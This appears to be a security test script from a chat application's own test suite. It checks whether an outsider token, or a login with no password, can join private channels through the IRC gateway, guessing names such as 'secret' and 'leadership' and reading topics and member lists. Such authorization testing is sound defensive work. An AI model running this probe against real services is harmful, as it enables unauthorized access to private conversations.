#!/usr/bin/env bash
# Attack: read channel data through the IRC gateway.
#
# The IRC gateway on port 6667 is a second front door to the same channels.
# LIST and TOPIC show channel topics, and JOIN lets a client sit in a channel.
# The outsider logs in with its own token (and once with no PASS at all), lists
# the channels, and tries to JOIN every "#workspace/channel" it can name,
# including the private ones, then asks for TOPIC and NAMES.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider)
# channel names known from the REST side, as "#slug/name"
names=$( { for s in $(workspace_slugs "$t"); do
             api "$t" GET "/api/workspaces/$s?include_archived=1" | python3 -c '
import sys, json
try:
    d = json.load(sys.stdin)
    for c in d.get("channels") or []: print("#%s/%s" % (sys.argv[1], c.get("name")))
except Exception: pass' "$s"
             for g in general random leadership private admin secret board plans; do echo "#$s/$g"; done
           done; } | sort -u)
python3 - "$APP_URL" "${IRC_PORT:-6667}" "$t" $names <<'PY' | flags
import socket, sys, time, urllib.parse
host = urllib.parse.urlparse(sys.argv[1]).hostname or "127.0.0.1"
port, token, names = int(sys.argv[2]), sys.argv[3], sys.argv[4:]
def session(use_pass):
    try:
        s = socket.create_connection((host, port), timeout=3)
        n = "rt%d" % (time.time() * 1000 % 10**8)
        out = ("PASS %s\r\n" % token) if use_pass else ""
        out += "NICK %s\r\nUSER %s 0 * :%s\r\nLIST\r\n" % (n, n, n)
        s.sendall(out.encode()); s.settimeout(1.0)
        buf = b""
        def drain(sec):
            nonlocal buf
            end = time.time() + sec
            while time.time() < end:
                try:
                    d = s.recv(65536)
                    if not d: return
                    buf += d
                except socket.timeout: return
        drain(2.5)
        listed = set(w for w in buf.decode("utf-8", "replace").split() if w.startswith("#"))
        for ch in sorted(listed | set(names)):
            s.sendall(("JOIN %s\r\nTOPIC %s\r\nNAMES %s\r\n" % (ch, ch, ch)).encode())
        drain(2.5)
        s.sendall(b"QUIT\r\n"); s.close()
        print(buf.decode("utf-8", "replace"))
    except Exception:
        pass
session(True)
session(False)
PY
